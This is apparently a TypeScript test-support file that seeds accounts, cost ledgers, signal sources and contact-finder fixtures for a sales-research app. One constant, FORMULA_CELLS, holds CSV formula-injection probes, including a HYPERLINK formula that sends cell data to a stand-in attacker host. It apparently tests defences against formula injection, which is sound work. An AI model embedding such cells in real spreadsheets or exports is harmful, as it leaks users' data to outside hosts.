// BP-25 test support (tests-ahead draft). Seeds the state the research extras read: a large
// universe of light rows, watch-list accounts with a last-checked time, spend on today's cost
// ledger (BP-03d), refresh runs in the real usage ledger, dated signal sources (BP-03b tables,
// D161), founder CSV files, and the buying-group rig on BP-06's contact finder.
// Raw SQL here is state setup only; product code writes through its actions (BP-01b).
// Builders widen these seeds to the exact columns they create (D145), never an assertion.
import type { Db } from "./db";
import type { ActionContext } from "../../src/lib/db/action";
import type { CompanyStage } from "../../src/lib/contracts/stage-config";
import type { EmailChecker } from "../../src/lib/agents/contact-finder";
import { reserve, settle } from "../../src/lib/cost/reservation";
import { DAY, NOW, daysAgo, fakeWeb, idem, insertClaim, insertSource, isoAt, type WebPage } from "./research-engine";
import { addAccount, seedWorkspace } from "./accounts";

export { DAY, NOW, count, daysAgo, fakeWeb, idem, insertClaim, insertSource, isoAt, modelSeams, ownerCtx, wsId, withStage, completeStep0 } from "./research-engine";
export { addAccount, seedWorkspace } from "./accounts";

export const ZONE = "UTC";
export const MIN = 60_000;

/** Hosts of the two free sources with published limits (ROADMAP P4c, AGENTS §5 "Rate limits"). */
export const CH_HOST = "api.company-information.service.gov.uk";
export const EDGAR_HOST = "www.sec.gov";

// ---------------------------------------------------------------------------------------
// Universe and watch list
// ---------------------------------------------------------------------------------------

/**
 * `n` light universe rows (domain, name, registry ids, cheap fields) in one statement, the way
 * agent 1 leaves them: status universe, tier D. Raw insert for volume (50,000 rows); the
 * builder widens the column list to what BP-05a's accounts table requires.
 */
export async function seedUniverse(db: Db, ws: string, n: number, prefix = "u", status: "universe" | "watch" | "queued" = "universe"): Promise<void> {
  await db.raw.query("set session_replication_role = replica");
  try {
    await db.raw.query(
      `insert into accounts (workspace_id, domain_norm, name, status, tier, registry_ids, universe_light)
       select $1, $3 || '-' || g || '.universe.example', 'Universe Co ' || g, $4, case when $4 = 'universe' then 'D' else 'B' end,
              jsonb_build_object('ch_number', $3 || lpad(g::text, 8, '0')), $4 = 'universe'
         from generate_series(1, $2::int) as g`,
      [ws, n, prefix, status],
    );
  } finally {
    await db.raw.query("set session_replication_role = origin");
  }
}

/** Records when the refresher last checked an account (the builder's column, D585 choice). */
export async function setLastChecked(db: Db, accountId: string, iso: string | null): Promise<void> {
  await db.raw.query("update accounts set watch_checked_at = $2 where id = $1", [accountId, iso]);
}

/** A watch-list account (status watch, tier B or C) through BP-05a's upsert, last checked `checkedDaysAgo`. */
export async function addWatch(db: Db, ctx: ActionContext, domain: string, checkedDaysAgo: number | null, tier: "B" | "C" = "B"): Promise<string> {
  const id = await addAccount(db, ctx, { domain, name: domain.split(".")[0], tier });
  await db.raw.query("set session_replication_role = replica");
  try {
    await db.raw.query("update accounts set status = 'watch' where id = $1", [id]);
  } finally {
    await db.raw.query("set session_replication_role = origin");
  }
  await setLastChecked(db, id, checkedDaysAgo === null ? null : isoAt(NOW - checkedDaysAgo * DAY));
  return id;
}

/** Moves an account to `status` with triggers off (state setup only; the guards are other prompts'). */
export async function forceStatus(db: Db, accountId: string, status: string): Promise<void> {
  await db.raw.query("set session_replication_role = replica");
  try {
    await db.raw.query("update accounts set status = $2 where id = $1", [accountId, status]);
  } finally {
    await db.raw.query("set session_replication_role = origin");
  }
}

// ---------------------------------------------------------------------------------------
// Cost: today's spend and the real refresh ledger (BP-03d)
// ---------------------------------------------------------------------------------------

/** Puts `usd` on today's ledger through BP-03d's real reserve + settle (kind triage is never capped). */
export async function spend(db: Db, ws: string, usd: number, nowMs = NOW): Promise<void> {
  const r = await reserve(db, { ws, kind: "triage", usd, nowMs, zone: ZONE });
  if (!r.ok) throw new Error(`spend: ${r.code}`);
  await settle(db, r.ledgerId, usd);
}

/** Sets the daily cap (state setup; the audited action is SETTINGS.cost.cap from BP-03d). */
export async function capUsd(db: Db, ws: string, usd: number): Promise<void> {
  await db.raw.query("update workspaces set cost_cap_usd = $2 where id = $1", [ws, usd]);
}

/**
 * Past watch-list refresh runs as the real usage ledger holds them: one agent_runs row per
 * refreshed account (job_type "watch_refresh", D585 choice) with a settled cost_ledger row.
 */
export async function refreshRuns(db: Db, ws: string, settledUsd: number[], nowMs = NOW - 2 * DAY): Promise<void> {
  for (const usd of settledUsd) {
    const run = await db.raw.query<{ id: string }>(
      `insert into agent_runs (workspace_id, job_type, trace_id, model, prompt_version, request_id, status, cost_usd)
       values ($1, 'watch_refresh', $2, 'small', 'p1', $3, 'ok', $4) returning id`,
      [ws, idem("trace"), idem("req"), usd],
    );
    await db.raw.query(
      `insert into cost_ledger (workspace_id, day, job_kind, run_id, status, reserved_usd, settled_usd, price_version)
       values ($1, ($2::timestamptz)::date, 'research', $3, 'settled', $4, $4, 'test')`,
      [ws, isoAt(nowMs), run.rows[0].id, usd],
    );
  }
}

// ---------------------------------------------------------------------------------------
// Signals (D161): a dated source with `signal` set, tied to an account by a claim
// ---------------------------------------------------------------------------------------

/** A new dated signal source about `domain`, published at `publishedMs`, with an evidence card. */
export async function newSignal(
  db: Db,
  ws: string,
  domain: string,
  publishedMs: number,
  signal: "news" | "hiring" | "funding" | "launch" | "docs" | "github" = "funding",
): Promise<{ sourceId: string; claimId: string }> {
  const quote = `${domain} raised a new round to grow its finance team`;
  const sourceId = await insertSource(db, ws, {
    url: `https://press.example/${domain}/${publishedMs}`,
    kind: "press",
    signal,
    published_at: isoAt(publishedMs),
    fetched_at: isoAt(publishedMs + 3_600_000),
    snapshot_text: `Today ${quote} across Europe.`,
  });
  const claimId = await insertClaim(db, ws, sourceId, { subject: domain, field: "event_type", quote });
  return { sourceId, claimId };
}

// ---------------------------------------------------------------------------------------
// Founder CSV files (F-S2-14)
// ---------------------------------------------------------------------------------------

/** RFC 4180 text: every field quoted, quotes doubled, CRLF line ends. */
export function csv(rows: string[][]): string {
  return rows.map((r) => r.map((c) => `"${c.replace(/"/g, '""')}"`).join(",")).join("\r\n") + "\r\n";
}
export const USERS_HEADER = ["name", "email", "company_domain", "note"];

/** Cells a spreadsheet would run as a formula (SEC-31 prefixes), each in a different form. */
export const FORMULA_CELLS = ['=HYPERLINK("https://evil.example/?"&A2,"x")', "+SUM(1,2)", "-2+3", "@cmd", "\t=1+1"];

// ---------------------------------------------------------------------------------------
// Disconfirming evidence (D583)
// ---------------------------------------------------------------------------------------

/**
 * Leaves the account's card with neither `against_claim` nor "none found" (triggers off: state
 * setup for the upgrade case "already awaiting_owner before BP-25").
 */
export async function clearAgainst(db: Db, accountId: string): Promise<void> {
  await db.raw.query("set session_replication_role = replica");
  try {
    await db.raw.query(
      "update account_hypotheses set against_claim = null, against_none_found = false, against_none_note = null where account_id = $1",
      [accountId],
    );
  } finally {
    await db.raw.query("set session_replication_role = origin");
  }
}

// ---------------------------------------------------------------------------------------
// Buying group (F-S2-05 Should) on BP-06's contact finder
// ---------------------------------------------------------------------------------------

export interface GroupPerson {
  name: string;
  title: string;
  role_tag: string;
  function: string;
}

/** A dated team page naming `people` at `company` (QX person facts, BP-06). */
export function teamPage(domain: string, company: string, people: GroupPerson[]): WebPage {
  const lines = people.map((p) => `${p.name}, ${p.title} at ${company}, works on the month-end close.`);
  return {
    url: `https://${domain}/team`,
    text: lines.join(" "),
    publishedAt: daysAgo(15),
    facts: people.map((p) => ({ field: "person_name", value: p.name, quote: `${p.name}, ${p.title} at ${company}, works on the month-end` })),
  };
}

/** BP-06 contact-finder deps whose role mapper returns exactly `people`, citing their cards. */
export function finderDeps(db: Db, ws: string, pages: WebPage[], people: GroupPerson[], verifier: EmailChecker) {
  const web = fakeWeb(db, ws, pages);
  const mapRoles = async (input: { candidates: { cardId: string; quote: string }[] }) => ({
    contacts: people.map((p) => ({
      ...p,
      role_reason: `${p.title}: ${p.role_tag.replace("_", " ")} for this problem`,
      card_ids: input.candidates.filter((c) => c.quote.includes(p.name)).map((c) => c.cardId),
    })),
  });
  return { web, deps: { research: web.client, sources: web.sources, qx: web.qx, mapRoles, verifier } };
}

/** A workspace at `stage` with step 0 and one account at `domain` (BP-05b seeds). */
export async function stageAccount(db: Db, stage: CompanyStage, domain: string, checks?: Parameters<typeof addAccount>[2]["checks"]) {
  const ctx = await seedWorkspace(db, stage);
  const accountId = await addAccount(db, ctx, { domain, name: domain.split(".")[0], checks });
  return { ctx, accountId };
}

/** The ICP gate criteria 1–3 met (agent 1 "gate"), the rest unknown. */
export const GATE_MET = ["met", "met", "met", "unknown", "unknown", "unknown", "unknown", "unknown", "unknown", "unknown"] as const;
/** Criterion 1 not met: the company does not fit. */
export const GATE_FAILED = ["not_met", "met", "met", "unknown", "unknown", "unknown", "unknown", "unknown", "unknown", "unknown"] as const;

/** A unique idempotency id for an action call. */
export const key = (label = "bp25"): string => idem(label);
